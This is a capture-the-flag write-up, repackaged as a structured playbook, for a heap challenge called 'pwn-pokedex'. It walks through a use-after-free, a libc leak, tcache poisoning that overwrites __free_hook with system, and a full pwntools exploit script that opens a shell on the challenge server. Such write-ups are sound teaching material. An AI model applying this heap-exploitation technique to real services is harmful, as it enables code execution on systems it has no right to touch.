# pwn-pokedex

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3F7557A0B0510073`
> Repository: V3innn/ctf-writeups
> Original path: jeanne_hack_ctf-2026/pwn-pokedex/README.md
> Source: https://github.com/V3innn/ctf-writeups/blob/2c58e3f6450274631e5d4b21e033d7d385a35f78/jeanne_hack_ctf-2026/pwn-pokedex/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** Jeanne Hack CTF 2026
**Difficulty:** 

## Description

Professor Oak has developed a new prototype of the Pokédex, still in its testing phase. You can add your favorite Pokémon to it, but the code seems a bit unpredictable... Some say it might contain hidden features that even the Professor doesn't know about! nc pwn.jeanne-hack-ctf.org 9002 category: pwn difficulty: medium libc version: 2.27

## Concept

The Pokédex implements a simple heap manager but contains multiple memory management bugs.

## Objective

Reproduce the documented solution for pwn-pokedex and recover the flag.

## Prerequisites

- The challenge provided a custom libc and dynamic loader. To ensure that the binary runs locally under the same environment as the remote service, we used pwninit to patch the executable with the given libc and ld. $ pwninit

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 7/9 snippets parsed; none executed.

## Indicators

- Security Protections
- Unrestricted Allocation Size
- Use-After-Free & Double-Free
- Stage 1 — Libc Leak

## Tools

netcat, python, pwntools, gdb, checksec

## Phases

### analysis: Security Protections

We then checked the enabled mitigations on the patched binary: Therefore, the intended solution focuses on heap exploitation and libc hijacking.

```bash
checksec pokedex_patched
[*] '/home/vein/sec/jeanne_hack_ctf-2026/pwn-pokedex/pokedex_patched'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    RUNPATH:    b'.'
    Stripped:   No
```

### analysis: Unrestricted Allocation Size

The program allows allocations up to 1280 bytes: This lets us allocate both: Small chunks (tcache) Large chunks (unsorted bin) This is useful for controlled heap grooming and leaking libc.

```c
if (!v1 || v1 > 1280) error;
```

### analysis: Use-After-Free & Double-Free

In release_pokemon(), freed pointers are not cleared: The slot remains valid, allowing: Editing freed chunks Inspecting freed chunks Freeing the same chunk again This creates a use-after-free and potential double-free vulnerability.

```c
free(ptr);
```

### analysis: Stage 1 — Libc Leak

We allocate and free 2 large chunks: We compute libc base:

```python
malloc(0, 1280, 'trash-0')
malloc(1, 1280, 'trash-1')
free(0)
insp3ct(0)
```

### analysis: Stage 1 — Libc Leak (command 2)

We allocate and free 2 large chunks: We compute libc base:

```python
libc.address = leak - 0x3ebca0
```

### analysis: Stage 2 — Tcache Poisoning

We prepare a tcache chunk: Using UAF, we overwrite its forward pointer:

```python
malloc(2, 0x60, 'trash-3)
free(2)
```

### analysis: Stage 2 — Tcache Poisoning (command 2)

We prepare a tcache chunk: Using UAF, we overwrite its forward pointer:

```python
edit(2, 8, p64(libc.sym.__free_hook))
```

### analysis: Stage 3 — Code Execution

We allocate twice:

```python
malloc(3, 0x60, '/bin/sh\x00')
malloc(4, 0x60, p64(libc.sym.system))
```

### analysis: Stage 3 — Code Execution (command 2)

We allocate twice:

```python
__free_hook = system
```

### analysis: Stage 3 — Code Execution (command 3)

We allocate twice:

```python
free(3)
```

### analysis: POC

Perform the documented POC step.

**Expected:** ┌──(vein㉿DESKTOP-9OL88GK)-[~/sec/jeanne_hack_ctf-2026/pwn-pokedex]
└─$ ./exploit.py REMOTE
[+] Opening connection to pwn.jeanne-hack-ctf.org on port 9002: Done
/home/vein/sec/jeanne_hack_ctf-2026/pwn-pokedex/./exploit.py:26: BytesWarning: Text is not bytes; assuming ASCII, no guarantees. See https://docs.pwntools.com/#bytes
  ru      = lambda delims, drop=True  :p.recvuntil(delims, drop, timeout=context.timeout)
[*] main arena: 0x7fac3a125ca0
[*] libc base : 0x7fac39d3a000
[*] Switching to interactive mode
<REDACTED_FLAG>
$

### exploitation: Full Exploit Script

Perform the documented Full Exploit Script step.

```python
#!/usr/bin/env python3

from pwn import *

elf = context.binary = ELF('./pokedex_patched', checksec=False)
libc = ELF('./libc.so.6', checksec=False)
context.log_level = 'debug'
context.terminal = ['tmux', 'split', '-h']

gdbscript = '''

    continue

'''

def start():
    if args.GDB:
        return gdb.debug(elf.path, gdbscript=gdbscript)
    if args.REMOTE:
        return remote('pwn.jeanne-hack-ctf.org', 9002)
    else:
        return process(elf.path)

convert = lambda x                  :x if type(x)==bytes else str(x).encode()
s       = lambda data               :p.send(convert(data))
sa      = lambda delim, data        :p.sendafter(convert(delim), convert(data), timeout=context.timeout)
sl      = lambda data               :p.sendline(convert(data))
sla     = lambda delim,data         :p.sendlineafter(convert(delim), convert(data), timeout=context.timeout)
ru      = lambda delims, drop=True  :p.recvuntil(delims, drop, timeout=context.timeout)
r       = lambda n                  :p.recv(n)
rl      = lambda                    :p.recvline()
  
def malloc(idx, size, data):
    sla('> ', '1')
    sla(': ', idx)
    sla(': ', size)
    sla(': ', data)

def edit(idx, size, data):
    sla('> ', '2')
    sla(': ', idx)
    sla(': ', size)
    sla(': ', data)  

def free(idx):
    sla('> ', '3')
    sla(': ', idx)

def insp3ct(idx):
    sla('> ', '4')
    sla(': ', idx)

p = start()

malloc(0, 1280, 'trash-0')
malloc(1, 1280, 'trash-1')
  
free(0)

insp3ct(0)
ru(' 0: ')
MAIN_ARENA = int(rl().strip(), 16)
libc.address = MAIN_ARENA - 0x3ebca0
info('main arena: ' + hex(MAIN_ARENA))
info('libc base : ' + hex(libc.address))
  
malloc(2, 0x60, 'trash-2')
free(2)
edit(2, 8, p64(libc.sym.__free_hook))
 
malloc(3, 0x60, '/bin/sh\x00')
malloc(4, 0x60, p64(libc.sym.system))
  
free(3)
sl('cat flag.txt')

p.interactive()
```

## Source

- Repository: `V3innn/ctf-writeups`
- Path: `jeanne_hack_ctf-2026/pwn-pokedex/README.md`
- Commit: `2c58e3f6450274631e5d4b21e033d7d385a35f78`
- URL: https://github.com/V3innn/ctf-writeups/blob/2c58e3f6450274631e5d4b21e033d7d385a35f78/jeanne_hack_ctf-2026/pwn-pokedex/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
